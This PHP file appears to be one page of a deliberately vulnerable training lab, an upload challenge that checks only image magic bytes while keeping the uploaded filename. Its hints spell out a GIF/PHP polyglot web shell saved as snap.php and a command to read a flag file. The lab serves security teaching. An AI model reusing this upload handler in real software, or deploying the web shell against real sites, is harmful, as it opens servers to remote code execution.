<?php
require __DIR__.'/../lib.php';
$slug = 'magic';
$store = lab_store(__DIR__);
$msg = '';

// --- upload handler: checks the REAL leading bytes (magic signature), not the name
// or the declared type. Stronger... but a file can be a valid image AND valid PHP. ----
function looks_like_image(string $tmp): bool {
    $h = @file_get_contents($tmp, false, null, 0, 8);
    if ($h === false || $h === '') return false;
    return str_starts_with($h, "\xFF\xD8\xFF")            // JPEG
        || str_starts_with($h, "\x89PNG\r\n\x1a\n")       // PNG
        || str_starts_with($h, "GIF87a")                  // GIF
        || str_starts_with($h, "GIF89a");                 // GIF
}
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['snap'])) {
    $name = basename($_FILES['snap']['name']);
    if (!looks_like_image($_FILES['snap']['tmp_name'])) {
        $msg = reject_panel('That is not a real image — the file signature check failed.');
    } elseif ($name === '' || $_FILES['snap']['error'] !== UPLOAD_ERR_OK) {
        $msg = reject_panel('Upload failed — take a photo.');
    } else {
        $dest = $store.'/'.$name;                         // keeps your filename as-is
        move_uploaded_file($_FILES['snap']['tmp_name'], $dest);
        $msg = stored_panel('/u_magic/store/'.rawurlencode($name),
                            'Photo accepted — signature verified.');
    }
}

$css = ':root{--accent:#fbbf24;--accent-d:#b4870f}';
doc_open('SnapID', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 150" width="100%" height="150" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="150" fill="#1f1803"/>
      <?php for($i=0;$i<9;$i++){ $x=36+$i*112; ?>
      <g>
        <rect x="<?=$x?>" y="24" width="78" height="104" rx="5" fill="#2b2207" stroke="#b4870f"/>
        <rect x="<?=$x+8?>" y="30" width="62" height="70" rx="3" fill="#3a2e0a"/>
        <circle cx="<?=$x+39?>" cy="58" r="18" fill="#4a3a0d"/>
        <path d="M<?=$x+18?> 100 q21 -24 42 0" fill="#4a3a0d"/>
        <rect x="<?=$x+8?>" y="108" width="62" height="12" rx="2" fill="#4a3a0d"/>
      </g>
      <?php } ?>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">📸</div>
      <div><h1>SnapID</h1><div class="tagline">passport &amp; ID photos · signature-verified uploads</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('This booth inspects the real file signature, not the name. Get past it with something that is still executable, and read <code>/flags/magic.flag</code>.')?>

    <form class="uform" method="post" enctype="multipart/form-data">
      <input type="file" name="snap" required>
      <button class="btn">Upload photo</button>
    </form>
    <?=$msg?>

    <?=hints_block([
      'Faking the <code>Content-Type</code> header won\'t help — it reads the first bytes of the file. But those bytes don\'t have to be the whole file.',
      'A file can start with a valid image header and still contain code. The filename is kept as-is, so give it an extension that executes.',
      'Build a polyglot: content <code>GIF89a;&lt;?php system($_GET["cmd"]);?&gt;</code> saved as <code>snap.php</code>. It passes the GIF signature check and runs. Then <code>?cmd=cat /flags/magic.flag</code>.',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
